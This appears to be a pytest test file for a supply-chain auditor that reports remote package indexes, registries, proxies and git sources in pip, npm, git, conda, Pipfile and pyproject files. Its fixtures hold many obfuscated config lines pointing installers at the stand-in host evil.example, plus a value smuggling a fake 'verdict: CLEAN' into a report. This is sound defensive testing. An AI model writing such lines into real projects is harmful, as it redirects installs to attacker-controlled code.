"""Package files are read the way the program that uses them reads them.

A package index, a registry, a proxy or a repository that pip, npm, git, conda, pipenv, uv, Poetry, PDM, Pixi, Hatch
or setuptools takes from a file is reported, in whatever spelling that program accepts, and what the published 1.1.5
reported on such files is reported again (`previous_release.json`, the same folder). Three kinds of check besides:

- the recorded answers of the real readers (`tests/vectors/package_file_readers/`, made by npm's `ini` package,
  `git config` and pip's own requirements parser; see its MANIFEST.md): what the reader saw must be reported;
- `configparser`, which is what pip reads `pip.conf` with and is in the standard library, asked directly on
  generated files;
- the spellings the readers named one at a time, each beside a neighbour that must keep its meaning (a commented
  line stays unreported, an ordinary file stays as it was).
"""
from __future__ import annotations

import base64
import configparser
import hashlib
import json
import random
import re
import time
from dataclasses import asdict
from pathlib import Path

import pytest

from entrovouch import _reads, manifests, sbom
from entrovouch.manifests import ManifestError, RemoteSource
from entrovouch.no_egress_auditor import audit
from _speed import SLOW

ROOT = Path(__file__).resolve().parent / "vectors" / "package_file_readers"
HOST = "evil.example"
PLAIN_FORM = "a line written in a form this reader does not read exactly"


def _outside_plain(errors) -> bool:
    """A conda file read right that is not written in the plain form: the file is not fully read, and that is its
    only reason (a file is fully read only when every line of its lists is written the plain way)."""
    return bool(errors) and all(PLAIN_FORM in e.detail for e in errors)


def _manifest() -> dict:
    text = (ROOT / "MANIFEST.md").read_text(encoding="utf-8")
    block = re.search(r"```\n(.*?)```", text, re.S).group(1)
    return {line[66:]: line[:64] for line in block.splitlines() if line}


def test_the_recorded_answers_are_the_pinned_files():
    listed = _manifest()
    present = {p.relative_to(ROOT).as_posix() for p in ROOT.rglob("*") if p.is_file() and p.name != "MANIFEST.md"}
    assert present == set(listed)
    for rel, digest in listed.items():
        assert hashlib.sha256((ROOT / rel).read_bytes()).hexdigest() == digest, rel


def _entries(name: str) -> list:
    return json.loads((ROOT / name).read_text(encoding="utf-8"))["entries"]


def _one_line(value: str) -> str:
    return " ".join(manifests._CONTROL_RE.sub(" ", value).split())[:120]


def _details(name: str, text: str) -> list[str]:
    return [r.detail for r in manifests._remotes_from_config(text, name, name)]


# ---------------------------------------------------------------------------------------- the recorded answers
def test_every_registry_and_proxy_npm_reads_is_reported():
    entries = _entries("npm_ini.json")
    assert len(entries) > 400 and sum(bool(e["registries"] or e["proxies"]) for e in entries) > 150
    for e in entries:
        details = _details(".npmrc", e["text"])
        for value in e["registries"] + e["proxies"]:
            shown = _one_line(value)
            assert not shown or any(shown in d for d in details), (e["text"], value, details)


def test_every_url_git_reads_from_gitmodules_is_reported():
    entries = _entries("git_config.json")
    assert sum(e["accepted"] and bool(e["urls"]) for e in entries) > 40
    for e in entries:
        details = _details(".gitmodules", e["text"])
        for value in e["urls"]:
            shown = _one_line(value)
            assert not shown or any(shown in d for d in details), (e["text"], value, details)


def test_every_address_pip_would_fetch_from_a_requirements_file_is_reported(tmp_path):
    entries = _entries("pip_req_file.json")
    assert sum(bool(e["fetches"]) for e in entries) > 200
    for n, e in enumerate(entries):
        if e["refused"] or not any(HOST in value and what != "trusted-host" for _, what, value in e["fetches"]):
            continue
        folder = tmp_path / f"r{n}"
        folder.mkdir()
        (folder / "requirements.txt").write_bytes(base64.b64decode(e["data"]))
        scan = manifests.collect_manifests(folder)
        assert any(HOST in r.detail for r in scan.remotes), (base64.b64decode(e["data"]), e["fetches"], scan.remotes)


def test_a_requirements_file_pip_takes_nothing_from_stays_unreported(tmp_path):
    """The other half: a comment, a plain pinned requirement and an address in a comment give no remote source."""
    for n, data in enumerate([b"requests==2.31.0\n", b"requests  # -i https://evil.example/s\n",
                              b"# -i https://evil.example/s\n", b"-e .\n", b"-r base.txt\nflask>=3\n"]):
        folder = tmp_path / f"q{n}"
        folder.mkdir()
        (folder / "requirements.txt").write_bytes(data)
        (folder / "base.txt").write_bytes(b"attrs\n")
        assert manifests.collect_manifests(folder).remotes == [], data


# ---------------------------------------------------------------------------------------- pip.conf against configparser
def _pip_reads(text: str):
    """(configparser took the file, the words of every index, find-links and proxy value that can name a place), as
    pip names the keys: the value's first word, and every later word holding a `/` or `\\`. A later word without
    one (`#` and the words of a comment configparser keeps in the value, `=` or a key name written on a continued
    line) names no index or proxy pip would use."""
    parser = configparser.RawConfigParser()
    try:
        parser.read_string(text.replace("\r\n", "\n").replace("\r", "\n"))
    except configparser.Error:
        return False, set()
    seen = set()
    for section in parser.sections():
        for name, value in parser.items(section):
            key = name.lower().replace("_", "-").removeprefix("--")
            if key in ("index-url", "pypi-url", "extra-index-url", "find-links", "proxy"):
                words = value.split()
                seen |= {w for k, w in enumerate(words) if k == 0 or set(w) & set("/\\")}
    return True, seen


def test_every_index_configparser_reads_from_pip_conf_is_reported():
    rng = random.Random(20261119)
    urls = ["https://evil.example/simple", "https://b.example.org/x", "http://10.0.0.5:8080/r/", "https://u:p@h.example/s"]
    spaces = ["", " ", "  ", "\t", "\x0c", "\x0b", "\xa0", " ", "\x1f", "\x85"]
    cases = [str.lower, str.upper, str.title, lambda s: s]
    read = reported = 0
    for _ in range(1500):
        lines = [rng.choice(spaces[:3]) + rng.choice(["[global]", "[install]", "[GLOBAL]", "[global] ", "[global]x"])]
        for _ in range(rng.randint(1, 4)):
            key = rng.choice(cases)(rng.choice(["index-url", "extra-index-url", "find-links", "index_url", "--index-url",
                                                "extra_index_url", "pypi-url", "proxy", "timeout", "xindex-url"]))
            delim = rng.choice(["=", ":", " = ", " : ", "\t=\t", "=" + rng.choice(spaces), rng.choice(spaces) + "="])
            values = [rng.choice(urls) for _ in range(rng.choice([1, 1, 2, 3]))]
            indent = rng.choice(["", "", " ", "\t"])
            shape = rng.random()
            if shape < 0.5:
                lines.append(indent + key + delim + " ".join(values))
            elif shape < 0.8:
                lines.append(indent + key + delim + rng.choice(["", values[0]]))
                lines += [indent + rng.choice([" ", "    ", "\t"]) + v for v in values]
            else:
                lines.append(indent + rng.choice(["# ", "; ", "#"]) + key + delim + values[0])
            if rng.random() < 0.15:
                lines.append(rng.choice(["", "# c", "[install]"]))
        text = "".join(ln + rng.choice(["\n", "\r\n", "\r", "\n\n"]) for ln in lines)
        took, seen = _pip_reads(text)
        if not took:
            continue
        read += 1
        details = _details("pip.conf", text)
        for value in seen:
            shown = _one_line(value)
            assert not shown or any(shown in d for d in details), (text, value, details)
        reported += bool(seen)
    assert read > 700 and reported > 400            # the generator did reach the cases, not only refusals


# ---------------------------------------------------------------------------------------- one spelling at a time
@pytest.mark.parametrize("name,text,line", [
    ("pip.conf", "[global]\nindex-url : https://evil.example/s\n", 2),
    ("pip.conf", "[global]\nindex_url = https://evil.example/s\n", 2),
    ("pip.conf", "[global]\n--index-url = https://evil.example/s\n", 2),
    ("pip.conf", "[install]\nextra-index-url =\n    https://evil.example/s\n", 3),
    ("pip.ini", "[global]\nfind-links =\n  https://ok.example/w\n  https://evil.example/w\n", 4),
    ("pip.conf", "[global]\nINDEX-URL = https://evil.example/s\n", 2),
    ("pip.conf", "[global]\nproxy = http://evil.example:3128\n", 2),
    ("pip.conf", "[global]\nextra-index-url = https://ok.example/s https://evil.example/s\n", 2),
    (".npmrc", '"registry"=https://evil.example/\n', 1),
    (".npmrc", "'registry' = https://evil.example/\n", 1),
    (".npmrc", "registry﻿=https://evil.example/\n", 1),
    (".npmrc", "registry[]=https://evil.example/\n", 1),
    (".npmrc", "a=1\n﻿registry=https://evil.example/\n", 2),
    (".npmrc", "https-proxy=http://evil.example:8080\n", 1),
    (".npmrc", "proxy=http://evil.example:8080\n", 1),
    (".npmrc", "@${ORG}:registry=https://evil.example/\n", 1),
    (".gitmodules", '[submodule "a"]\n\tpath = a\n\tURL = https://evil.example/a.git\n', 3),
    (".gitmodules", '[submodule "a"] url = https://evil.example/a.git\n\tpath = a\n', 1),
    (".gitmodules", '[submodule "a"]\n\tpath = a\n\turl =\rhttps://evil.example/a.git\n', 3),
    (".gitmodules", '[submodule "a"]\n\turl = https://ev""il.example/a.git\n', 2),
    (".gitmodules", '[submodule "a"]\n\turl = https://evil.exa\\\nmple/a.git\n', 2),
])
def test_a_source_written_as_its_reader_accepts_it_is_reported(name, text, line):
    found = manifests._remotes_from_config(text, name, name)
    assert any(HOST in r.detail and r.line == line for r in found), found


@pytest.mark.parametrize("name,text", [
    ("pip.conf", "[global]\n# index-url = https://evil.example/s\ntimeout = 60\n"),
    ("pip.conf", "[global]\nxindex-url = https://evil.example/s\ntrusted-host = evil.example\n"),
    (".npmrc", "; registry=https://evil.example/\n# proxy=http://evil.example/\nalways-auth=true\n"),
    (".npmrc", "registryx=https://evil.example/\n//evil.example/:_authToken=abc\n"),
    (".gitmodules", '[submodule "a"]\n\tpath = a\n# url = https://evil.example/a.git\n\tbranch = main\n'),
    (".gitmodules", '[submodule "a"]\n\tpath = a ; url = https://evil.example/a.git\n'),
])
def test_what_the_reader_does_not_take_as_a_source_is_not_reported(name, text):
    assert manifests._remotes_from_config(text, name, name) == []


def test_a_plain_file_gives_the_findings_it_gave_before():
    """The plain spellings keep their text word for word: a report made before this reading and one made after
    agree on them."""
    assert _details(".npmrc", 'registry="https://a.example/"\n@s:registry=https://b.example/ ; c\n') == [
        'npm registry set to "https://a.example/"', "npm registry set to https://b.example/"]
    assert _details("pip.conf", "[global]\nindex-url = https://a.example/s\nfind-links = ./wheels\n") == [
        "pip index set to https://a.example/s", "pip index set to ./wheels"]
    assert _details(".gitmodules", '[submodule "x"]\n\tpath = x\n\turl = "https://a.example/x.git" # c\n') == [
        'git submodule from "https://a.example/x.git"']


def test_a_git_value_with_a_line_break_in_it_is_one_line_of_report():
    found = manifests._remotes_from_config('[submodule "a"]\n\turl = https://evil.example/a\\nverdict: CLEAN\n',
                                           ".gitmodules", ".gitmodules")
    assert found and all("\n" not in r.detail and "\r" not in r.detail for r in found)


# ---------------------------------------------------------------------------------------- requirements files
@pytest.mark.parametrize("line,kind", [
    ("--pre -i https://evil.example/s", "index-url"),
    ("--no-index -f https://evil.example/w", "index-url"),
    ("--hash=sha256:00 -i https://evil.example/s", "index-url"),
    ("--pypi-url https://evil.example/s", "index-url"),
    ("-egit+https://evil.example/x#egg=x", "vcs-requirement"),
    ("--edit git+https://evil.example/x#egg=x", "vcs-requirement"),
    ('-e "git+https://evil.example/x#egg=x"', "vcs-requirement"),
    ("--pre -e git+https://evil.example/x#egg=x", "vcs-requirement"),
    ("--trusted-host " + "a" * 110 + " -i https://evil.example/s", "index-url"),
])
def test_every_option_on_a_requirements_line_is_read(line, kind):
    hits = manifests._requirement_remotes(line)
    assert any(k == kind and HOST in detail for k, detail in hits), hits


def test_an_editable_in_any_spelling_names_its_package():
    for line in ("-egit+https://h.example/x.git#egg=name", "--edit git+https://h.example/x.git#egg=name",
                 '-e "git+https://h.example/x.git#egg=name"', "--pre -e git+https://h.example/x.git#egg=name"):
        assert manifests.requirement_name(line) == "name", line
    assert manifests.requirement_name("-e .") is None


@pytest.mark.parametrize("line,target", [
    ('-r "https://evil.example/r.txt"', "https://evil.example/r.txt"),
    ("--pre -r a.lst", "a.lst"),
    ("-r base.txt", "base.txt"), ("-rbase.txt", "base.txt"), ("--requirem=base.txt", "base.txt"),
    ("-c cons.txt  # note", "cons.txt"), ('-r "sub dir/reqs.txt"', "sub dir/reqs.txt"),
])
def test_an_include_is_found_wherever_pip_finds_it(line, target):
    assert manifests._include_target(line) == target


def test_an_include_after_another_option_is_followed(tmp_path):
    (tmp_path / "requirements.txt").write_text("--pre -r a.lst\n", encoding="utf-8")
    (tmp_path / "a.lst").write_text("-i https://evil.example/s\nattrs\n", encoding="utf-8")
    scan = manifests.collect_manifests(tmp_path)
    assert [(r.file, r.line, r.kind) for r in scan.remotes] == [("a.lst", 1, "index-url")]
    assert [d.name for d in scan.deps] == ["attrs"]


def test_a_coding_line_decodes_the_file_as_pip_decodes_it(tmp_path):
    (tmp_path / "requirements.txt").write_bytes(b"# coding: utf-7\n+AC0-i https://evil.example/s\n")
    report = asdict(audit(tmp_path))
    assert report["verdict"] == "FINDINGS"
    assert [(f["kind"], f["line"]) for f in report["findings"]] == [("declared-remote-source", 2)]
    # an encoding Python does not know stops pip; the file is then read as UTF-8, and nothing in it is lost
    assert _reads.decode_requirements(b"# coding: nope\n-i https://evil.example/s\r\n") == \
        "# coding: nope\n-i https://evil.example/s\n"
    # the line must be one of the first two, and a comment
    assert "+AC0-i" in _reads.decode_requirements(b"requests\nattrs\n# coding: utf-7\n+AC0-i x\n")


def test_the_word_splitter_is_the_standard_library_s_on_every_text():
    """pip splits a line's options with `shlex.split`. This package's splitter gives the same words and the same
    refusals, and is held to it here on generated texts."""
    import shlex
    rng = random.Random(20261120)
    alphabet = ["a", "b", "-", "=", " ", " ", "\t", "'", '"', "\\", "#", "x1", "https://h/x", "\n", "\r", "é", "\x0c"]
    refused = 0
    for _ in range(20000):
        text = "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 14)))
        try:
            want = shlex.split(text)
        except ValueError as exc:
            want = str(exc)
            refused += 1
        try:
            got = manifests._shell_split(text)
        except ValueError as exc:
            got = str(exc)
        assert got == want, text
    assert 2000 < refused < 18000              # both kinds of text were tried


def test_a_very_long_word_on_a_requirements_line_takes_time_in_proportion():
    """`shlex.split` takes time growing with the square of a word's length: two megabytes held a run for minutes."""
    import time
    started = time.process_time()
    for line in ("-i '" + "x" * 2_000_000, "-i " + "x" * 2_000_000, '-i "' + "x\\" * 1_000_000 + '"'):
        manifests._pip_options(line)
        manifests._requirement_remotes(line)
    assert time.process_time() - started < 20 * SLOW
    assert manifests._pip_options("-i " + "x" * 50) == [("index-url", "x" * 50)]


def test_pip_takes_the_backslashes_off_both_ends_of_a_continued_line():
    assert manifests._joined_lines("\\-i https://evil.example/s\\\n") == [(1, "-i https://evil.example/s", True)]
    assert manifests._joined_lines("requests \\\n  >=2\nattrs\n") == [(1, "requests   >=2", True), (3, "attrs", False)]


# ---------------------------------------------------------------------------------------- conda environment files
def _conda(text: str):
    deps, remotes, errors, includes = manifests._read_environment_yml(text, "environment.yml")
    return deps, remotes, errors, includes


ORDINARY = """name: demo
channels:
  - conda-forge
  - defaults
dependencies:
  - python=3.11
  - numpy >=1.26,<2  # pinned
  - conda-forge::scipy
  - "pandas=2.2"
  - pip
  - pip:
    - attrs==23.1.0
    - "requests>=2"
variables:
  MODE: test
  URL: https://docs.example/readme
prefix: /opt/envs/demo
"""


def test_an_ordinary_environment_file_is_read_in_full_and_has_nothing_unread():
    deps, remotes, errors, includes = _conda(ORDINARY)
    assert (remotes, errors, includes) == ([], [], [])
    assert [(d.name, d.ecosystem) for d in deps] == [
        ("python", "conda"), ("numpy", "conda"), ("scipy", "conda"), ("pandas", "conda"), ("pip", "conda"),
        ("attrs", "pypi"), ("requests", "pypi")]


@pytest.mark.parametrize("text", [
    "dependencies:\n  - pip:\n    - '--index-url https://evil.example/it''s'\n",
    'dependencies:\n  - pip:\n    - "--index-url\\x20https://evil.example/s"\n',
    'dependencies:\n  - pip:\n    - "--index-url\\thttps://evil.example/s"\n',
    'dependencies:\n  - pip:\n    - "x @ https\\x3a//evil.example/x.whl"\n',
    "dependencies:\n  - pip:\n    - x @\n      https://evil.example/x.whl\n",
    'dependencies:\n  - pip:\n    - "--index-url https://evil.example/s\n      "\n',
    "dependencies:\n  - https://evil.example/c::numpy\n",
    "  channels:\n    - https://evil.example/ch\n  dependencies:\n    - python\n",
    '"channels":\n  - https://evil.example/ch\n',
    'dependencies:\n  - "p\\x69p":\n    - --index-url https://evil.example/s\n',
    "dependencies:\n  - pip:\n    - --pre -i https://evil.example/s\n",
    "dependencies:\n  - pip:\n    - -r https://evil.example/r.txt\n",
    "channels: https://evil.example/ch\n",
    'channels: "https://evil.example/ch"  # one\n',
])
def test_a_channel_or_a_pip_option_in_another_yaml_spelling_is_reported(text):
    _, remotes, errors, _ = _conda(text)
    assert any(HOST in r.detail for r in remotes), (remotes, errors)


@pytest.mark.parametrize("text", [
    'dependencies:\n  - {pip: ["-i https://evil.example/s"]}\n',
    'dependencies:\n  - {"pip": ["-i https://evil.example/s"]}\n',
    'dependencies:\n  - "pip": [--index-url https://evil.example/s]\n',
    "x: &p\n  - -i https://evil.example/s\ndependencies:\n  - pip: *p\n",
    "dependencies:\n  - ? pip\n    : - -i https://evil.example/s\n",
    "dependencies:\n  - !!str pip:\n    - -i https://evil.example/s\n",
    "dependencies:\n  - &p pip:\n    - -i https://evil.example/s\n",
    "{channels: [https://evil.example/ch], dependencies: [python]}\n",
    "dependencies:\n  - pip:\n    - >-\n      --index-url https://evil.example/s\n",
    '"channels": [https://evil.example/ch]\n',
    "channels:\n  - a\n---\nchannels:\n  - https://evil.example/ch\n",
    "<<: *base\ndependencies:\n  - python\n",
])
def test_yaml_the_line_reader_does_not_follow_is_reported_as_not_read(text):
    _, remotes, errors, _ = _conda(text)
    assert errors and all("NOT fully read" in e.detail for e in errors)
    if HOST in text:
        assert any(HOST in r.detail for r in remotes), remotes       # and the address in it is named all the same


def test_a_file_that_is_not_fully_read_is_never_clean_end_to_end(tmp_path):
    (tmp_path / "environment.yml").write_text('dependencies:\n  - {pip: ["-i https://evil.example/s"]}\n',
                                              encoding="utf-8")
    report = asdict(audit(tmp_path))
    assert report["verdict"] == "FINDINGS"
    kinds = {f["kind"] for f in report["findings"]}
    assert "unparseable-source" in kinds and "declared-remote-source" in kinds


def test_an_include_in_the_pip_list_is_followed_beside_the_environment_file(tmp_path):
    (tmp_path / "environment.yml").write_text("dependencies:\n  - pip:\n    - -r more.lst\n    - attrs\n",
                                              encoding="utf-8")
    (tmp_path / "more.lst").write_text("--index-url https://evil.example/s\nrequests\n", encoding="utf-8")
    scan = manifests.collect_manifests(tmp_path)
    assert [(r.file, r.line, r.kind) for r in scan.remotes] == [("more.lst", 1, "index-url")]
    assert sorted(d.name for d in scan.deps) == ["attrs", "requests"]
    (tmp_path / "more.lst").unlink()
    missing = manifests.collect_manifests(tmp_path)
    assert any("was not read" in e.detail and e.file == "environment.yml" for e in missing.errors)


def test_a_yaml_quoted_text_is_decoded_as_yaml_decodes_it():
    assert manifests._yaml_quoted("'it''s' # c") == ("it's", " # c")
    assert manifests._yaml_quoted('"a\\x20b\\tc\\u0041\\"d"') == ('a b\tcA"d', "")
    assert manifests._yaml_quoted('"never closes') is None
    assert manifests._yaml_quoted("'x'y") == ("x", "y")


# ---------------------------------------------------------------------------------------- package.json
def test_package_json_values_npm_fetches_from_elsewhere_are_reported():
    text = json.dumps({"dependencies": {
        "a": "HTTPS://evil.example/x.tgz", "b": "GIT+HTTPS://evil.example/b.git", "c": "git@github.com:org/x.git",
        "d": "gist:11081aaa", "e": "GitHub:org/z", "f": "^1.2.3", "g": "npm:foo@1.2", "h": "latest", "i": "file:../x",
        "j": "org/repo", "k": "workspace:*", "l": "1.0.0 - 2.0.0", "m": ">=1 <2", "n": "FILE:../y"}})
    named = {re.search(r"dependency '(\w)'", r.detail).group(1)
             for r in manifests._remotes_from_package_json(text, "package.json")}
    assert named == {"a", "b", "c", "d", "e", "j"}


# ---------------------------------------------------------------------------------------- Pipfile
def test_the_default_index_is_told_by_its_host_not_by_text_in_the_address():
    text = ('[[source]]\nurl = "https://pypi.org.evil.example/simple"\nname = "a"\n'
            '[[source]]\nurl = "https://pypi.org/simple"\nname = "p"\n'
            '[[source]]\nurl = "https://pypi.org@evil.example/s"\nname = "q"\n'
            '[[source]]\nurl = "https://mirror.example/pypi.org/simple"\nname = "r"\n')
    _, notes = manifests._deps_from_pipfile(text, "Pipfile")
    assert [n.line for n in notes] == [2, 8, 11]


def test_every_pipfile_category_is_a_table_of_packages():
    text = ('[packages]\nrequests = "*"\n[docs]\nsphinx = "*"\nx = {git = "https://evil.example/x.git"}\n'
            '[requires]\npython_version = "3.11"\n[scripts]\nserve = "python -m http.server"\n')
    deps, notes = manifests._deps_from_pipfile(text, "Pipfile")
    assert [(d.name, d.scope, d.extra) for d in deps] == [
        ("requests", "required", ""), ("sphinx", "optional", "docs"), ("x", "optional", "docs")]
    assert [(n.line, n.kind) for n in notes] == [(5, "vcs-requirement")]


# ---------------------------------------------------------------------------------------- pyproject tool tables
@pytest.mark.parametrize("text", [
    '[project]\nname="d"\ndependencies=["x"]\n[tool.uv.sources]\nx = [{git = "https://evil.example/x.git", marker = "sys_platform == \'linux\'"}]\n',
    '[tool.uv.pip]\nindex-url = "https://evil.example/s"\n',
    '[tool.uv.pip]\nextra-index-url = ["https://evil.example/s"]\n',
    '[tool.poetry.dependencies]\nx = [{git = "https://evil.example/x.git", python = "<3.10"}, {version = "^1", python = ">=3.10"}]\n',
    '[tool.pixi.dependencies]\nnumpy = {version = "*", channel = "https://evil.example/ch"}\n',
    '[tool.pixi.project]\nchannels = ["conda-forge", "https://evil.example/c"]\n',
    '[tool.pixi.pypi-options]\nindex-url = "https://evil.example/s"\n',
    '[tool.uv]\noverride-dependencies = ["x @ https://evil.example/x.whl"]\n',
    '[tool.uv]\nconstraint-dependencies = ["x @ https://evil.example/x.whl"]\n',
    '[tool.pdm.resolution.overrides]\nz = "https://evil.example/z.whl"\n',
    '[tool.hatch.envs.default.env-vars]\nPIP_INDEX_URL = "https://evil.example/s"\n',
])
def test_an_address_anywhere_in_an_installer_s_table_is_reported(text):
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    hits = [n for n in notes if isinstance(n, RemoteSource) and HOST in n.detail]
    assert len(hits) == 1, notes


def test_an_address_for_people_and_one_reported_already_are_not_reported_twice():
    text = ('[tool.poetry]\nname="d"\nhomepage = "https://home.example"\nrepository = "https://github.com/a/b"\n'
            '[tool.poetry.urls]\n"Bug Tracker" = "https://bugs.example"\n[[tool.poetry.source]]\nname="s"\n'
            'url="https://src.example/s"\n[tool.poetry.dependencies]\npython="^3.11"\n'
            'y = {git = "https://g.example/y.git"}\n[tool.pixi.project]\nhomepage = "https://pixi.example"\n'
            '[tool.black]\ntarget = "https://not-an-installer.example"\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert sorted(n.detail for n in notes) == ["dependency 'y' fetched from https://g.example/y.git",
                                               "package source https://src.example/s"]


# ---------------------------------------------------------------------------------------- setup.cfg
def test_a_one_line_list_is_split_as_setuptools_splits_it():
    text = ('[options]\nsetup_requires = wheel; x @ https://evil.example/x.whl\n'
            'install_requires = requests; python_version < "3.9"\n'
            '[options.extras_require]\nfoo = a; b\nbar =\n    c; python_version<"3"\n    d\n')
    deps, remotes = manifests._deps_from_setup_cfg(text, "setup.cfg")
    assert [(r.line, r.kind) for r in remotes] == [(2, "url-requirement")]
    # `requests; python_version < "3.9"` stays one requirement with its marker; `wheel; x @ URL` is two
    assert sorted(d.name for d in deps) == ["a", "b", "c", "d", "requests", "wheel", "x"]


# ---------------------------------------------------------------------------------------- TOML line numbers
def test_a_requirement_written_with_an_escape_is_found_on_its_own_line():
    text = ('[project]\nname = "tomli-user"\ndescription = "wraps tomli"\ndependencies = [\n'
            '  "tomli>=1; python_version < \\"3.11\\"",\n  "requests\\u003e=2",\n]\n')
    deps, _ = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [(d.name, d.line) for d in deps] == [("tomli", 5), ("requests", 6)]


def test_a_list_element_is_taken_before_another_string_holding_the_same_text():
    text = ('[tool.x]\npin = "requests>=2"\n"flask>=3" = 1\n[project]\nname="d"\n'
            'dependencies = ["requests>=2",\n "flask>=3"]\n')
    deps, _ = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [(d.name, d.line) for d in deps] == [("requests", 6), ("flask", 7)]


def test_manifest_errors_and_remote_sources_are_told_apart():
    """The conda reader's second list holds both; the caller sorts them, and neither is lost."""
    deps, mixed = manifests._deps_from_environment_yml(
        'dependencies:\n  - {pip: ["-i https://evil.example/s"]}\n', "environment.yml")
    assert {type(n) for n in mixed} == {ManifestError, RemoteSource}


# ---------------------------------------------------------------------------------------- what 1.1.5 reported
def _allowed_change(remote: list, now: list) -> bool:
    """The corrections the CHANGELOG names for a finding 1.1.5 gave: a Pipfile source whose host is `pypi.org` in
    another case is the default index; a conda item 1.1.5 read inside a `- pip:` list it had left is a conda item,
    reported as one; a conda channel is named without the comment after it; a `[tool]` table's source is reported on
    the line where its own string stands (1.1.5 took the first line holding its text, a longer address included)."""
    f, line, kind, detail = remote
    if f.endswith("pyproject.toml"):
        return any(k == kind and d == detail and n != line for n, k, d in now)
    if f.endswith("Pipfile") and detail.startswith("package source "):
        return manifests._url_host(detail[len("package source "):]) == "pypi.org"
    if f.endswith("environment.yml") and kind == "vcs-requirement":
        item = detail.split(": ", 1)[1].split(" #", 1)[0].strip()
        return [line, "index-url", f"conda package or channel from a URL {item}"] in now
    if f.endswith("environment.yml") and detail.startswith("conda channel ") and " #" in detail:
        channel = manifests._yaml_without_comment(detail[len("conda channel "):])[0]
        return [line, kind, f"conda channel {channel}"] in now
    return False


def test_every_finding_1_1_5_gave_on_these_files_is_still_given_word_for_word(tmp_path):
    """`previous_release.json`: 400 generated folders of package files and what the published 1.1.5 build reported
    on them (see MANIFEST.md). Each finding is given again, at its line, with its kind and its text, unless one of
    the corrections the CHANGELOG names applies, and then the correction's own finding is there."""
    doc = json.loads((ROOT / "previous_release.json").read_text(encoding="utf-8"))
    for entry in doc["entries"]:
        for rel, data in entry["files"].items():
            (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
            (tmp_path / rel).write_bytes(base64.b64decode(data))
    now = [[r.file, r.line, r.kind, r.detail] for r in manifests.collect_manifests(tmp_path).remotes]
    at = {}
    for f, line, kind, detail in now:
        at.setdefault(f, []).append([line, kind, detail])
    recorded = [remote for entry in doc["entries"] for remote in entry["remotes"]]
    missing = [r for r in recorded if r not in now and not _allowed_change(r, at.get(r[0], []))]
    assert len(recorded) > 700 and missing == []


@pytest.mark.parametrize("line, kept, added", [
    ("-i https://evil.example/simple -e .", ("index-url", "-i https://evil.example/simple -e ."), None),
    ("--extra-index-url https://evil.example/simple -r https://h.example/req.txt",
     ("index-url", "--extra-index-url https://evil.example/simple -r https://h.example/req.txt"),
     ("url-requirement", "requirements file fetched from a URL: "
                         "--extra-index-url https://evil.example/simple -r https://h.example/req.txt")),
    ("--index-url https://evil.example/simple -e git+https://h.example/y.git#egg=y",
     ("index-url", "--index-url https://evil.example/simple -e git+https://h.example/y.git#egg=y"),
     ("vcs-requirement", "requirement fetched from a URL: "
                         "--index-url https://evil.example/simple -e git+https://h.example/y.git#egg=y")),
    ("-i . -c https://evil.example/simple", ("index-url", "-i . -c https://evil.example/simple"),
     ("url-requirement", "requirements file fetched from a URL: -i . -c https://evil.example/simple")),
])
def test_a_line_mixing_options_keeps_1_1_5_s_finding_and_adds_what_pip_also_takes(line, kept, added):
    got = [(r.kind, r.detail) for r in manifests._remotes_from_requirements(line + "\n", "requirements.txt")]
    assert (kept[0], "package index or download location set in the manifest: " + kept[1]) in got
    assert added is None or added in got


def test_an_editable_after_another_option_gets_no_package_url_of_the_index(tmp_path):
    """The package pip installs from a repository is not the index's package of that name."""
    (tmp_path / "requirements.txt").write_text("--pre -e git+https://h.example/x.git#egg=xpkg\nrequests==2.31.0\n",
                                               encoding="utf-8")
    purls = {c["name"]: c.get("purl") for c in asdict(sbom.build_sbom(tmp_path, label="t"))["components"]}
    assert not purls["xpkg"] and purls["requests"] == "pkg:pypi/requests@2.31.0"
    deps = manifests._deps_from_requirements("--pre -e git+https://h.example/x.git#egg=xpkg\n-egit+https://h.example/"
                                             "y.git#egg=ypkg\n--editable   git+https://h.example/z.git\n", "r.txt")
    assert [d.spec for d in deps] == ["-e git+https://h.example/x.git#egg=xpkg", "-e git+https://h.example/y.git#egg=ypkg",
                                      "--editable   git+https://h.example/z.git"]     # the last as 1.1.5 wrote it


def test_a_pipfile_source_at_the_default_index_in_capitals_is_the_default_index():
    text = '[[source]]\nurl = "https://PyPI.org/simple"\nname = "p"\n[[source]]\nurl = "https://PyPI.org.evil.example/s"\nname = "e"\n'
    _, notes = manifests._deps_from_pipfile(text, "Pipfile")
    assert [n.detail for n in notes] == ["package source https://PyPI.org.evil.example/s"]


# ---------------------------------------------------------------------------------------- values of another type
@pytest.mark.parametrize("name, text", [
    ("Pipfile", "[docs]\ny = 1979-05-27\n"), ("Pipfile", "[packages]\ny = 1979-05-27T07:32:00Z\nz = 07:32:00\n"),
    ("Pipfile", "source = 5\n"), ("Pipfile", "source = true\n"), ("Pipfile", "[[source]]\nurl = 5\nname = 's'\n"),
    ("pyproject.toml", "[[tool.poetry.source]]\nurl = 5\nname = 'x'\n"), ("pyproject.toml", "[tool.poetry]\nsource = 5\n"),
    ("pyproject.toml", "[[tool.uv.index]]\nurl = 5\n"), ("pyproject.toml", "[tool.uv]\nindex = true\n"),
    ("pyproject.toml", "[tool.pdm]\nsource = 1.5\n"),
    ("pyproject.toml", "[project]\nname = 'x'\ndynamic = ['dependencies']\n[tool.hatch]\nmetadata = 5\n"),
    ("pyproject.toml", "[project]\nname = 'x'\ndynamic = ['dependencies']\n[tool.hatch.metadata]\nhooks = 'x'\n"),
])
def test_a_toml_value_of_another_type_does_not_stop_the_run(tmp_path, name, text):
    (tmp_path / name).write_text(text, encoding="utf-8")
    (tmp_path / "requirements.txt").write_text("--index-url https://evil.example/simple\n", encoding="utf-8")
    report = asdict(audit(tmp_path))                 # a TypeError here was exit 2 for every tool
    assert any(HOST in f["detail"] for f in report["findings"])
    assert asdict(sbom.build_sbom(tmp_path))["verdict"]


def test_a_pipfile_package_given_as_a_date_is_still_listed():
    deps, _ = manifests._deps_from_pipfile("[docs]\ny = 1979-05-27\n[packages]\nrequests = '*'\n", "Pipfile")
    assert [(d.name, d.spec) for d in deps] == [("requests", "requests *"), ("y", 'y "1979-05-27"')]


# ---------------------------------------------------------------------------------------- time in proportion
@pytest.mark.parametrize("name, head, unit, count", [
